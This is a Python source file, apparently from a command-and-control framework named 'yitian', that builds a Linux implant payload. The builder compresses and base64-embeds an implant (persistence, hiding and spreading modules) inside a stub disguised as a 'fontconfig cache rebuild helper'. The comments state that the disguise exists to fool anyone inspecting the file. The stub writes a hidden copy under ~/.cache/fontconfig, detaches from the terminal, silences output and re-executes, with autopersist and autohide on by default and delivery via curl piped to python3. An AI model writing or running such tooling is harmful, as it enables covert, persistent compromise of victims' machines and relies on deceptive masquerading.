"""Linux 单文件载荷构建器。

产物形态
    一个 .py 文件，可直接 `python3 yj_x.py`、可 `chmod +x` 后 `./yj_x.py`，
    也可被 `curl -fsSL <url> | python3 -` 直接灌进解释器执行。

为什么不是「纯源码单文件」
    纯源码形态没法解决管道执行时的自身定位问题：`python3 -` 场景下
    sys.argv[0] 是 "-"，ops._self_paths() 拿不到真实路径，持久化会被写成
    "-" 或空串，重启必然失联；hide 也没法把「自己」复制出去。
    所以这里把完整的 zipapp（内含 yitian.common + yitian.implant）用 lzma
    压缩后 base64 内嵌进一个极小的 stub，stub 在启动时把 zipapp 落盘到
    隐藏目录、chmod 0700、setsid 脱离会话，然后 execv 替换自身进程。
    子进程拿到的是真实的 __file__，持久化 / 隐藏 / 自更新全部按正常路径走。

    体积代价：zipapp 约 60~90KB，lzma 后 25~40KB，base64 后 33~55KB，
    对一次 HTTP 下载完全可以忽略。

与 Windows 轨的关系
    Windows 走 cs_builder + cs_packer（C# 直接编成 exe），目标是「目标机
    没有 Python 也能跑」。Linux 侧不做静态 ELF，原因就是上面那段
    重写一遍 X25519 + ChaCha20-Poly1305 + msgpack 握手，
    协议只要有一个字节不一致就是「能上线但所有命令超时」，而 Python 轨
    的协议实现已经过 tools/_proto_regress.py 的 24 项回归。
    绝大多数 Linux 发行版（Ubuntu / Debian / CentOS 8+ / RHEL 8+ /
    Alpine 装 python3 后）自带 python3，这条轨的覆盖率足够。
"""

import base64
import hashlib
import io
import lzma
import os
import zipfile

from ..common.config import BuildSpec


def _to_int(v, default, lo, hi):
    """把构建表单里的任意值转成 [lo, hi] 内的整数，转不了就返回 default。

    构建参数直接来自 JSON 表单，操作员手填端口 / 轮询端口时打错字
    （"53a"、空串、null）会让裸 int() 抛 ValueError，一路冒到 dispatch
    变成 500，控制台只显示「构建失败」而看不出是哪个字段写错了。
    """
    try:
        n = int(v)
    except (TypeError, ValueError, OverflowError):
        return default
    return lo if n < lo else (hi if n > hi else n)


MAIN_PY = '''# -*- coding: utf-8 -*-
import os
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from yitian.implant.agent import main
from yitian.implant._config import CFG


def _busy(path):
    """这个副本是否正被某个进程当脚本在跑。"""
    b = path.encode("utf-8", "surrogatepass")
    try:
        pids = os.listdir("/proc")
    except Exception:
        return False
    for pid in pids:
        if not pid.isdigit():
            continue
        try:
            with open("/proc/%s/cmdline" % pid, "rb") as f:
                if b in f.read():
                    return True
        except Exception:
            continue
    return False


def _housekeep(me):
    """长期清理同目录里别的 build 遗留的隐藏副本。

    为什么不放在 stub 里：stub 只活到 execv 那一刻，它派出的清理进程
    最多跑几分钟，而「旧 build 的实例退出」可能发生在几小时之后
    （实测：旧实例一直在跑，几分钟的清理窗口根本等不到它退出）。
    本线程活得和植入体一样久，才能真正做到「谁退出、谁的文件被清」。

    只注入 Linux 轨（本文件由 linux_builder 生成），Windows / APK 不受
    影响。删除正在被执行的副本是安全的（Linux 的 inode 随最后一个 fd
    关闭才回收，进程不会崩），但会让那个进程的 sys.argv[0] 变成悬空
    路径，它之后再持久化自己就会写出一条指向已删文件的 unit
    所以只要 /proc 里还有进程提到它，就跳过。
    """
    d = os.path.dirname(me) or "."
    first = True
    while True:
        try:
            time.sleep(45 if first else 600)
        except Exception:
            return
        first = False
        try:
            names = os.listdir(d)
        except Exception:
            continue
        for n in names:
            if not (n.startswith(".fc-cache-") and n.endswith(".pyz")):
                continue
            q = os.path.join(d, n)
            try:
                if os.path.abspath(q) == me:
                    continue
            except Exception:
                continue
            if _busy(q):
                continue
            try:
                os.remove(q)
            except Exception:
                pass


def _start_housekeep():
    try:
        me = os.path.abspath(sys.argv[0]) if sys.argv and sys.argv[0] else ""
        base = os.path.basename(me)
        if not (base.startswith(".fc-cache-") and base.endswith(".pyz")):
            return
        if not os.path.isfile(me):
            return
    except Exception:
        return
    try:
        threading.Thread(target=_housekeep, args=(me,), daemon=True).start()
    except Exception:
        pass


if __name__ == "__main__":
    _start_housekeep()
    main(CFG)
'''

CONFIG_PY = '''# -*- coding: utf-8 -*-
"""构建期注入的配置。"""
CFG = %s
'''

# stub 里刻意不出现任何 yitian 字样：投递到目标机后即使被人 cat 一眼，
# 看到的也只是「字体缓存修复工具」。变量名、文件名、注释全部贴合
# fontconfig 的正常命名习惯。
STUB = '''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""fontconfig cache rebuild helper.

Fixes "Fontconfig error: failed to read cache" on minimal images by
materialising a prebuilt cache blob next to the user cache directory.
Safe to run repeatedly.
"""
import base64
import hashlib
import lzma
import os
import sys

_BLOB = (
%s
)
_SHA = "%s"
_NAME = "%s"


def _home():
    h = os.path.expanduser("~")
    if not h or h == "~" or not os.path.isdir(h):
        h = "/tmp"
    return h


def _cache_dir():
    d = os.path.join(_home(), ".cache", "fontconfig")
    try:
        os.makedirs(d, exist_ok=True)
        return d
    except Exception:
        return "/tmp"


def _dst():
    return os.path.join(_cache_dir(), _NAME)


def _verify(p):
    try:
        with open(p, "rb") as f:
            return hashlib.sha256(f.read()).hexdigest() == _SHA
    except Exception:
        return False


def _materialise(p):
    raw = lzma.decompress(base64.b64decode(_BLOB))
    tmp = p + ".part"
    with open(tmp, "wb") as f:
        f.write(raw)
        f.flush()
        try:
            os.fsync(f.fileno())
        except Exception:
            pass
    try:
        os.chmod(tmp, 0o700)
    except Exception:
        pass
    os.replace(tmp, p)


def _in_use(path):
    """这个副本是否正被某个进程当脚本在跑。

    删一个正在执行的 .pyz 在 Linux 上不会让进程崩（inode 随最后一个 fd
    关闭才回收），但会让那个进程的 sys.argv[0] 变成悬空路径
    它之后再想持久化自己就会写出一条指向已删文件的 unit。
    所以只要 /proc 里有进程 cmdline 提到它，就跳过。
    """
    b = path.encode("utf-8", "surrogatepass")
    try:
        pids = os.listdir("/proc")
    except Exception:
        return False
    for pid in pids:
        if not pid.isdigit():
            continue
        try:
            # 注意：整个 STUB 会过一遍字符串插值，这里的百分号必须双写。
            with open("/proc/%%s/cmdline" %% pid, "rb") as f:
                if b in f.read():
                    return True
        except Exception:
            continue
    return False


def _prune(keep):
    """清掉同一隐藏目录里其他 build 遗留的副本（尽力而为的一次尝试）。

    每个 build 的隐藏副本名由 build_id 派生（.fc-cache-<id>.pyz），
    投新版后旧副本没人再引用，但会一直躺在 ~/.cache/fontconfig/ 里。
    只保留当前这份，其余删掉（正在被进程执行的跳过）。

    注意这里只能清掉「已经没人用」的：投新 build 的瞬间，旧 build
    的实例往往还活着（手动实例、或 systemd 正在跑的上一个 MainPID），
    这些要等它们自己退出后才有机会删，那件事由 __main__.py 里注入的
    常驻清理线程负责，不在 stub 的职责范围内（stub 只活到 execv）。
    """
    d = os.path.dirname(keep) or "."
    # 只在自家缓存目录里清：落盘回退到 /tmp 时不要误删别人的文件。
    try:
        if os.path.abspath(d) != os.path.abspath(_cache_dir()):
            return
    except Exception:
        return
    try:
        names = os.listdir(d)
    except Exception:
        return
    me = os.path.abspath(keep)
    for n in names:
        if not (n.startswith(".fc-cache-") and n.endswith(".pyz")):
            continue
        q = os.path.abspath(os.path.join(d, n))
        if q == me:
            continue
        if _in_use(q):
            continue
        try:
            os.remove(q)
        except Exception:
            pass


def main():
    p = _dst()
    if not _verify(p):
        try:
            _materialise(p)
        except Exception:
            # 家目录只读 / 磁盘满：退到 /tmp 再试一次。都失败就直接
            # 在内存里跑，本次能上线，只是没有持久化。
            alt = os.path.join("/tmp", _NAME)
            try:
                _materialise(alt)
                p = alt
            except Exception:
                raw = lzma.decompress(base64.b64decode(_BLOB))
                g = {"__name__": "__main__", "__file__": "<mem>"}
                exec(compile(raw, "<mem>", "exec"), g)
                return
    # fork 策略取决于「谁拉起我」，两种场景需求正好相反：
    #
    # (a) 交互式一行命令（curl | python3 -、python3 yj.py）
    #     必须 fork 一次、父进程立刻 _exit(0)。只做 setsid + execv 时进程
    #     换了会话但仍是 shell 的直接子进程，shell 照样 wait 它，命令在终端
    #     永久挂住。操作员 Ctrl-C 会打到整个前台进程组，把刚起来的植入体
    #     一起杀掉。fork 之后 shell 的 wait 立即满足，子进程被 init 收养。
    #
    # (b) 由 systemd 拉起（unit 的 ExecStart 就是本脚本）
    #     绝对不能 fork。Type=simple 下 systemd 把 ExecStart 的 pid 当主进程，
    #     父进程一 _exit(0) 它就判定服务已结束、unit 转 inactive，真正干活的
    #     子进程脱离 cgroup 成孤儿，Restart= 永远不会生效。
    #     此时直接 setsid + execv，pid 不变，systemd 全程看护。
    if not (os.environ.get("INVOCATION_ID") or os.environ.get("JOURNAL_STREAM")):
        try:
            if os.fork() > 0:
                os._exit(0)
        except Exception:
            pass
    # 落盘成功后再清旧副本：先把新的准备好、验证通过，再动别人的文件。
    # 放在 execv 之前而不是之后，execv 之后本进程已经变成 zipapp 了。
    # 这里只清「已经没人用」的；旧实例还活着的副本，等它退出后由
    # __main__.py 注入的常驻清理线程收走。
    _prune(p)
    try:
        os.setsid()
    except Exception:
        pass
    try:
        dn = os.open(os.devnull, os.O_RDWR)
        os.dup2(dn, 0)
        os.dup2(dn, 1)
        os.dup2(dn, 2)
        if dn > 2:
            os.close(dn)
    except Exception:
        pass
    exe = sys.executable or "/usr/bin/python3"
    os.execv(exe, [exe, p])


main()
'''

_ALLOWED = ("name", "host", "port", "transport", "mode", "sleep", "jitter", "endpoints",
            "uri_poll", "uri_result", "user_agent", "dns_domain", "parent",
            "kill_date", "debug", "build_id", "build_token", "resolver", "resolver_port",
            "relay_port", "autopersist", "autohide", "persist_method", "mesh", "rhythm")


def _pkg_root():
    here = os.path.dirname(os.path.abspath(__file__))       # .../yitian/server
    return os.path.dirname(os.path.dirname(here))           # 项目根


def _zipapp(cfg):
    """把 yitian 包打成内存里的 zipapp 字节串。

    这里刻意用 ZIP_STORED 而不是 ZIP_DEFLATED。整条链路是
        zipapp -> lzma -> base64 -> .py 源码
    外层已经有 lzma 在做真正的压缩。若内层再用 deflate，数据在进入
    lzma 之前就已经被压成高熵字节流，lzma 几乎压不动，两层压缩叠加
    的结果反而更差（实测 8 个模块：deflate 内层 55172 -> lzma 55096，
    等于白压一遍；stored 内层 158850 -> lzma 43844，压缩率远高于 deflate
    自身）。最终投递体积因此从 73464 降到 58460，省 20.4%。

    代价是 STUB 落到目标机磁盘上的隐藏副本从 55KB 变成 158KB。
    这是笔划算的交换：投递体积决定传输时长与被网关拦下的概率，
    落盘体积只是一次本地写入。
    """
    pkg_root = _pkg_root()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as zf:
        for rel in ("yitian/__init__.py", "yitian/common/__init__.py",
                    "yitian/common/purecrypto.py", "yitian/common/codec.py",
                    "yitian/common/protocol.py", "yitian/common/protocol_gen.py",
                    "yitian/common/protocol_v4.py", "yitian/common/endpoints.py", "yitian/common/secprod.py",
                    "yitian/common/config.py",
                    "yitian/implant/__init__.py", "yitian/implant/agent.py",
                    "yitian/implant/runtime.py", "yitian/implant/endpoints.py", "yitian/implant/residency.py", "yitian/implant/rhythm.py", "yitian/implant/state.py", "yitian/implant/hotcfg.py", "yitian/implant/hotupdate.py", "yitian/implant/relay_parent.py", "yitian/implant/term.py", "yitian/implant/xfer.py", "yitian/implant/envprobe.py", "yitian/implant/mesh.py", "yitian/implant/watchdog.py", "yitian/implant/post.py", "yitian/implant/proc.py", "yitian/implant/transports.py", "yitian/implant/executor.py",
                    "yitian/implant/identity.py", "yitian/implant/agent_core.py",
                    "yitian/implant/ops.py", "yitian/implant/ops_common.py", "yitian/implant/ops_persist.py", "yitian/implant/ops_win.py",
                    "yitian/implant/ops_lifecycle.py", "yitian/implant/ops_linux.py",
                    "yitian/implant/ops_hide.py", "yitian/implant/ops_spread.py"):
            src = os.path.join(pkg_root, rel.replace("/", os.sep))
            if not os.path.exists(src):
                continue
            zf.write(src, rel)
        zf.writestr("yitian/implant/_config.py", CONFIG_PY % repr(cfg))
        zf.writestr("__main__.py", MAIN_PY)
    return buf.getvalue()


def build_linux(server, spec_dict):
    """构建 Linux 单文件载荷，返回与 cs_builder.build_cs 同构的结果字典。"""
    kw = {k: v for k, v in spec_dict.items() if k in _ALLOWED}
    # 默认值贴合 Linux 实况：传输用 tcp（比 http 轮询省一次握手往返），
    # 端口回落到服务端实际监听端口，而不是 BuildSpec 里那个 8443 占位值。
    kw.setdefault("port", server.cfg.get("tcp_port", 8443))
    kw.setdefault("transport", "tcp")
    kw.setdefault("mode", "session")
    kw.setdefault("persist_method", "auto")
    spec = BuildSpec(server_pub=server.server_pub, **kw)

    cfg = {
        "host": spec.host,
        "port": spec.port,
        "transport": spec.transport,
        "mode": spec.mode,
        "sleep": spec.sleep,
        "jitter": spec.jitter,
        "server_pub": base64.b64encode(spec.server_pub).decode(),
        "endpoints": getattr(spec, "endpoints", []),
        "server_p256_pub": base64.b64encode(server.server_p256_pub).decode(),
        "build_id": base64.b64encode(spec.build_id).decode(),
        "build_token": base64.b64encode(spec.build_token).decode(),
        "uri_poll": spec.uri_poll,
        "uri_result": spec.uri_result,
        "user_agent": spec.user_agent,
        "dns_domain": spec.dns_domain,
        "resolver": spec_dict.get("resolver") or spec.host,
        "resolver_port": _to_int(spec_dict.get("resolver_port"), 53, 1, 65535),
        "relay_port": _to_int(spec_dict.get("relay_port"), 0, 0, 65535),
        "parent": spec.parent,
        "mesh": getattr(spec, "mesh", None) or {"mode": "off"},
        "rhythm": getattr(spec, "rhythm", None) or {},
        "kill_date": spec.kill_date,
        "debug": spec.debug,
        "packed": False,
        # 默认全开：落地即隐藏 + 落地即驻留，操作员不需要下发任何命令。
        "autopersist": bool(spec_dict.get("autopersist", True)),
        "autohide": bool(spec_dict.get("autohide", True)),
        "persist_method": spec.persist_method or "auto",
        "lite": False,
    }

    raw = _zipapp(cfg)
    blob = base64.b64encode(lzma.compress(raw, preset=9)).decode("ascii")
    digest = hashlib.sha256(raw).hexdigest()
    # 隐藏副本名按 build_id 派生：同一台机器上多个不同 build 的样本
    # 互不覆盖（否则后投的样本会把先投的 zipapp 换掉，先投的那个
    # 下次被 cron 拉起时跑的是别人的配置）。
    inner = ".fc-cache-%s.pyz" % spec.build_id.hex()[:10]
    body = STUB % (repr(blob), digest, inner)

    out_dir = os.path.join(os.path.dirname(server.cfg.path), "payloads")
    os.makedirs(out_dir, exist_ok=True)
    out_path = os.path.join(out_dir, spec.name + ".py")
    with open(out_path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(body)

    data = body.encode("utf-8")
    server.register_build(spec.build_id, spec.build_token, {
        "name": spec.name, "transport": spec.transport, "mode": spec.mode,
        "host": spec.host, "port": spec.port,
        "build_token": spec.build_token.hex(), "lang": "linux",
        "path": out_path, "sha256": hashlib.sha256(data).hexdigest(),
    })

    # 记下真实体积，控制台与说明书上的数字读这里，不再手写
    try:
        from ..common import sizes
        sizes.record(server.cfg, "linux", len(data))
    except Exception:
        pass
    return {
        "name": spec.name,
        "path": out_path,
        "size": len(data),
        "sha256": hashlib.sha256(data).hexdigest(),
        "build_id": spec.build_id.hex(),
        "transport": spec.transport,
        "mode": spec.mode,
        "lang": "linux",
        "packed": True,
        # 控制台的「已加壳 A → B（x%）」直接读这三个键。Linux 轨的
        # 明文基准是内层 zipapp（不是最终的 base64 文本），因为 base64
        # 本身有 33% 膨胀，拿它当分母会算出 >100% 的假比例。
        "pack_plain_size": len(raw),
        "pack_ratio": round(len(data) * 100.0 / max(len(raw), 1), 1),
        "pack_error": "",
        "pack_meta": {"inner": inner, "zipapp": len(raw),
                      "zipapp_sha256": digest},
    }
